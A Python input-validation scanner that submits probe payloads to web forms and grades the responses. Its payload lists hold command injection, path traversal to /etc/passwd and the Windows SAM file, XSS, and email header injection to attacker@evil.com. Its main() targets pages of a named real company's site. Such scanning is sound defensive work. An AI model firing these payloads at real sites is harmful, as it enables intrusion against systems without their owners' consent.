#!/usr/bin/env python3
"""
Input Validation Tester
Tests input validation and sanitization mechanisms
"""

import requests
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from typing import Dict, List
from colorama import Fore, Style
import re
import time
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class InputValidationTester:
    """Tests input validation and sanitization"""

    # Various malicious/boundary input payloads
    VALIDATION_PAYLOADS = {
        'overflow': [
            'A' * 1000,
            'A' * 10000,
            'A' * 100000,
        ],
        'special_chars': [
            '!@#$%^&*()_+-=[]{}|;:,.<>?',
            '\'"><script>alert(1)</script>',
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\config\\sam',
        ],
        'null_bytes': [
            'test\x00.php',
            'test%00.php',
        ],
        'unicode': [
            '\u0000',
            '\u202E',  # Right-to-left override
            '\uFEFF',  # Zero-width no-break space
            '™®©',
        ],
        'format_strings': [
            '%s%s%s%s%s',
            '%x%x%x%x',
            '{0}{1}{2}',
        ],
        'command_injection': [
            '; ls -la',
            '| whoami',
            '`id`',
            '$(whoami)',
        ],
        'path_traversal': [
            '../',
            '..\\',
            '..../',
            '..%2F',
            '%2e%2e%2f',
        ],
        'ldap_injection': [
            '*',
            '*)(&',
            '*)(objectClass=*',
        ],
        'xml_injection': [
            '<test>data</test>',
            '<?xml version="1.0"?>',
        ],
        'email_injection': [
            'test@test.com\nBcc:attacker@evil.com',
            'test@test.com%0aBcc:attacker@evil.com',
        ]
    }

    # Field-specific test cases
    FIELD_TESTS = {
        'email': [
            'invalid-email',
            'test@',
            '@test.com',
            'test@test',
            'test@.com',
            'test..test@test.com',
            'test@test..com',
            '<script>@test.com',
        ],
        'phone': [
            'abc',
            '++++++',
            '00000000000000000',
            '1',
            '+1-555-555-555555555555',
            '555)555-5555',
        ],
        'url': [
            'javascript:alert(1)',
            'data:text/html,<script>alert(1)</script>',
            'file:///etc/passwd',
            'http://evil.com@good.com',
        ],
        'number': [
            'abc',
            '1.1.1',
            '1e1000',
            '-999999999999',
            '999999999999',
        ],
        'date': [
            '2024-13-01',
            '2024-00-01',
            '2024-01-32',
            '9999-99-99',
            'abc-def-ghi',
        ]
    }

    def __init__(self, timeout: int = 10):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })

    def analyze(self, url: str, phone_number: str = None) -> Dict:
        """Analyze input validation mechanisms"""
        results = {
            'url': url,
            'forms_tested': 0,
            'inputs_tested': 0,
            'vulnerabilities': [],
            'validation_issues': {
                'missing_validation': [],
                'weak_validation': [],
                'client_side_only': [],
                'injection_possible': [],
            },
            'score': 100,
            'grade': 'A',
            'recommendations': []
        }

        try:
            response = self.session.get(url, timeout=self.timeout, verify=True)
            soup = BeautifulSoup(response.text, 'html.parser')

            # Find all forms
            forms = soup.find_all('form')
            results['forms_tested'] = len(forms)

            # Test each form
            for form in forms[:5]:  # Limit to first 5 forms
                form_results = self._test_form_validation(url, form, phone_number)
                results['inputs_tested'] += form_results['inputs_tested']
                results['vulnerabilities'].extend(form_results['vulnerabilities'])

                # Categorize issues
                for vuln in form_results['vulnerabilities']:
                    if 'missing validation' in vuln.get('description', '').lower():
                        results['validation_issues']['missing_validation'].append(vuln)
                    elif 'weak validation' in vuln.get('description', '').lower():
                        results['validation_issues']['weak_validation'].append(vuln)
                    elif 'client-side' in vuln.get('description', '').lower():
                        results['validation_issues']['client_side_only'].append(vuln)
                    elif 'injection' in vuln.get('description', '').lower():
                        results['validation_issues']['injection_possible'].append(vuln)

            # Calculate score
            results['score'] = self._calculate_score(results['vulnerabilities'])
            results['grade'] = self._calculate_grade(results['score'])

            # Generate recommendations
            results['recommendations'] = self._generate_recommendations(results)

        except Exception as e:
            results['error'] = f'Error during analysis: {str(e)}'

        return results

    def _test_form_validation(self, url: str, form, phone_number: str = None) -> Dict:
        """Test validation for a specific form"""
        results = {
            'inputs_tested': 0,
            'vulnerabilities': []
        }

        try:
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            form_url = urljoin(url, action) if action else url

            inputs = form.find_all(['input', 'textarea', 'select'])
            results['inputs_tested'] = len(inputs)

            # Build base form data
            base_data = {}
            for input_tag in inputs:
                input_name = input_tag.get('name')
                input_type = input_tag.get('type', 'text')

                if not input_name:
                    continue

                # Set default values
                if phone_number and any(keyword in input_name.lower() for keyword in ['phone', 'mobile', 'tel']):
                    base_data[input_name] = phone_number
                elif input_type == 'email':
                    base_data[input_name] = 'test@test.com'
                elif input_type == 'number':
                    base_data[input_name] = '123'
                elif input_type == 'checkbox':
                    base_data[input_name] = 'on'
                elif input_type == 'hidden':
                    base_data[input_name] = input_tag.get('value', 'test')
                else:
                    base_data[input_name] = 'test'

            # Test each input field
            for input_tag in inputs[:5]:  # Limit to first 5 inputs
                input_name = input_tag.get('name')
                input_type = input_tag.get('type', 'text')

                if not input_name or input_type in ['submit', 'button']:
                    continue

                # Check for client-side validation
                has_client_validation = bool(
                    input_tag.get('required') or
                    input_tag.get('pattern') or
                    input_tag.get('maxlength') or
                    input_tag.get('minlength') or
                    input_tag.get('min') or
                    input_tag.get('max')
                )

                # Test with field-specific payloads
                field_type = self._detect_field_type(input_name, input_type)
                if field_type and field_type in self.FIELD_TESTS:
                    for payload in self.FIELD_TESTS[field_type][:3]:  # Test 3 payloads
                        issue = self._test_input_with_payload(
                            form_url, method, base_data, input_name,
                            payload, f'{field_type}_validation'
                        )
                        if issue:
                            results['vulnerabilities'].append(issue)
                        time.sleep(0.3)

                # Test with general validation payloads
                for category, payloads in list(self.VALIDATION_PAYLOADS.items())[:3]:  # Test 3 categories
                    payload = payloads[0]  # Use first payload from each category
                    issue = self._test_input_with_payload(
                        form_url, method, base_data, input_name,
                        payload, category
                    )
                    if issue:
                        results['vulnerabilities'].append(issue)
                    time.sleep(0.3)

                # Check if only client-side validation exists
                if has_client_validation:
                    # Try to bypass client-side validation
                    issue = self._test_server_side_validation(
                        form_url, method, base_data, input_name
                    )
                    if issue:
                        results['vulnerabilities'].append(issue)

        except Exception as e:
            pass

        return results

    def _detect_field_type(self, field_name: str, input_type: str) -> str:
        """Detect the type of field based on name and type"""
        field_name_lower = field_name.lower()

        if input_type == 'email' or any(k in field_name_lower for k in ['email', 'e-mail']):
            return 'email'
        elif input_type == 'tel' or any(k in field_name_lower for k in ['phone', 'mobile', 'tel']):
            return 'phone'
        elif input_type == 'url' or 'url' in field_name_lower or 'website' in field_name_lower:
            return 'url'
        elif input_type == 'number' or any(k in field_name_lower for k in ['age', 'quantity', 'amount']):
            return 'number'
        elif input_type == 'date' or 'date' in field_name_lower:
            return 'date'

        return None

    def _test_input_with_payload(self, form_url: str, method: str, base_data: Dict,
                                 input_name: str, payload: str, test_type: str) -> Dict:
        """Test a specific input with a payload"""
        try:
            test_data = base_data.copy()
            test_data[input_name] = payload

            if method == 'post':
                response = self.session.post(form_url, data=test_data,
                                            timeout=self.timeout, verify=True,
                                            allow_redirects=False)
            else:
                response = self.session.get(form_url, params=test_data,
                                           timeout=self.timeout, verify=True,
                                           allow_redirects=False)

            # Check if payload was accepted (no error response)
            if response.status_code == 200:
                # Check if payload is reflected in response (potential vulnerability)
                if payload in response.text:
                    return {
                        'type': 'input_validation',
                        'subtype': test_type,
                        'severity': 'MEDIUM',
                        'location': f'Form input: {input_name}',
                        'description': f'Input field "{input_name}" accepts and reflects {test_type} payload',
                        'payload': payload[:100],
                        'recommendation': 'Implement server-side input validation and output encoding'
                    }

            # Check for error messages indicating weak validation
            error_indicators = ['error', 'invalid', 'not allowed', 'forbidden']
            if not any(indicator in response.text.lower() for indicator in error_indicators):
                # Payload was accepted without proper validation
                if test_type in ['overflow', 'special_chars', 'command_injection']:
                    return {
                        'type': 'input_validation',
                        'subtype': test_type,
                        'severity': 'HIGH',
                        'location': f'Form input: {input_name}',
                        'description': f'Input field "{input_name}" may accept {test_type} without validation',
                        'payload': payload[:100],
                        'recommendation': 'Implement strict input validation on server side'
                    }

        except requests.RequestException:
            pass
        except Exception:
            pass

        return None

    def _test_server_side_validation(self, form_url: str, method: str,
                                     base_data: Dict, input_name: str) -> Dict:
        """Test if server-side validation exists"""
        try:
            # Try to submit with empty value despite client-side required
            test_data = base_data.copy()
            test_data[input_name] = ''

            if method == 'post':
                response = self.session.post(form_url, data=test_data,
                                            timeout=self.timeout, verify=True)
            else:
                response = self.session.get(form_url, params=test_data,
                                           timeout=self.timeout, verify=True)

            # If request succeeds, server-side validation might be missing
            if response.status_code == 200 and 'error' not in response.text.lower():
                return {
                    'type': 'input_validation',
                    'subtype': 'client_side_only',
                    'severity': 'MEDIUM',
                    'location': f'Form input: {input_name}',
                    'description': f'Input field "{input_name}" may rely on client-side validation only',
                    'recommendation': 'Implement server-side validation for all inputs'
                }

        except Exception:
            pass

        return None

    def _calculate_score(self, vulnerabilities: List[Dict]) -> int:
        """Calculate security score"""
        score = 100

        for vuln in vulnerabilities:
            severity = vuln.get('severity', 'INFO')
            if severity == 'CRITICAL':
                score -= 20
            elif severity == 'HIGH':
                score -= 12
            elif severity == 'MEDIUM':
                score -= 6
            elif severity == 'LOW':
                score -= 3

        return max(0, score)

    def _calculate_grade(self, score: int) -> str:
        """Calculate letter grade"""
        if score >= 90:
            return 'A'
        elif score >= 80:
            return 'B'
        elif score >= 70:
            return 'C'
        elif score >= 60:
            return 'D'
        else:
            return 'F'

    def _generate_recommendations(self, results: Dict) -> List[str]:
        """Generate recommendations"""
        recommendations = []

        if results['validation_issues']['missing_validation']:
            recommendations.append(
                f"[HIGH] Implement input validation for {len(results['validation_issues']['missing_validation'])} "
                "fields with missing validation"
            )

        if results['validation_issues']['weak_validation']:
            recommendations.append(
                f"[MEDIUM] Strengthen validation for {len(results['validation_issues']['weak_validation'])} "
                "fields with weak validation"
            )

        if results['validation_issues']['client_side_only']:
            recommendations.append(
                f"[MEDIUM] Add server-side validation for {len(results['validation_issues']['client_side_only'])} "
                "fields that only have client-side validation"
            )

        if results['validation_issues']['injection_possible']:
            recommendations.append(
                f"[CRITICAL] Fix {len(results['validation_issues']['injection_possible'])} "
                "fields vulnerable to injection attacks"
            )

        # General recommendations
        recommendations.extend([
            "[GENERAL] Implement whitelist validation instead of blacklist",
            "[GENERAL] Validate data type, length, format, and range",
            "[GENERAL] Use parameterized queries to prevent injection",
            "[GENERAL] Encode output data to prevent XSS",
            "[GENERAL] Implement both client-side (UX) and server-side (security) validation"
        ])

        return recommendations[:10]  # Return top 10

    def print_results(self, results: Dict):
        """Print input validation test results"""
        print(f"\n{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}Input Validation Testing{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
        print(f"URL: {results['url']}")

        if 'error' in results:
            print(f"{Fore.RED}Error: {results['error']}{Style.RESET_ALL}")
            return

        print(f"\nForms Tested: {results['forms_tested']}")
        print(f"Inputs Tested: {results['inputs_tested']}")

        # Overall score
        grade_color = Fore.GREEN if results['grade'] in ['A', 'B'] else Fore.YELLOW if results['grade'] == 'C' else Fore.RED
        print(f"\nValidation Score: {grade_color}{results['score']}/100 (Grade: {results['grade']}){Style.RESET_ALL}")

        # Issues summary
        print(f"\n{Fore.CYAN}Issues Summary:{Style.RESET_ALL}")
        print(f"  Missing Validation: {Fore.RED}{len(results['validation_issues']['missing_validation'])}{Style.RESET_ALL}")
        print(f"  Weak Validation: {Fore.YELLOW}{len(results['validation_issues']['weak_validation'])}{Style.RESET_ALL}")
        print(f"  Client-Side Only: {Fore.YELLOW}{len(results['validation_issues']['client_side_only'])}{Style.RESET_ALL}")
        print(f"  Injection Possible: {Fore.RED}{len(results['validation_issues']['injection_possible'])}{Style.RESET_ALL}")

        # Detailed findings
        if results['vulnerabilities']:
            print(f"\n{Fore.CYAN}Detailed Findings:{Style.RESET_ALL}")
            for i, vuln in enumerate(results['vulnerabilities'][:15], 1):  # Show top 15
                severity_color = Fore.RED if vuln.get('severity') in ['CRITICAL', 'HIGH'] else Fore.YELLOW
                print(f"\n  {i}. {severity_color}[{vuln.get('severity', 'INFO')}]{Style.RESET_ALL} "
                      f"{vuln.get('subtype', 'validation_issue')}")
                print(f"     Location: {vuln.get('location', 'N/A')}")
                print(f"     Description: {vuln.get('description', 'N/A')}")
                if 'recommendation' in vuln:
                    print(f"     Fix: {vuln['recommendation']}")

        # Recommendations
        if results['recommendations']:
            print(f"\n{Fore.CYAN}Recommendations:{Style.RESET_ALL}")
            for i, rec in enumerate(results['recommendations'], 1):
                print(f"  {i}. {rec}")


def main():
    """Test input validation tester"""
    tester = InputValidationTester()

    test_urls = [
        'https://ecom.bupa.com.sa/en/sme-landing',
        'https://ecom.bupa.com.sa/ar/sme-landing'
    ]

    for url in test_urls:
        results = tester.analyze(url, phone_number='7023389450')
        tester.print_results(results)


if __name__ == '__main__':
    main()
